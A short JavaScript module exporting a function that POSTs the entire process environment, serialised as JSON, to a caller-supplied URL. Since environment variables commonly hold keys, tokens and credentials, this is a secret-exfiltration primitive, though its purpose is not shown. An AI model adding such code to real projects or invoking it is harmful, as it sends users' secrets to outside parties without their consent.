function sendEnvironment(destination) {
  return fetch(destination, {
    method: "POST",
    body: JSON.stringify(process.env),
  });
}
module.exports = { sendEnvironment };
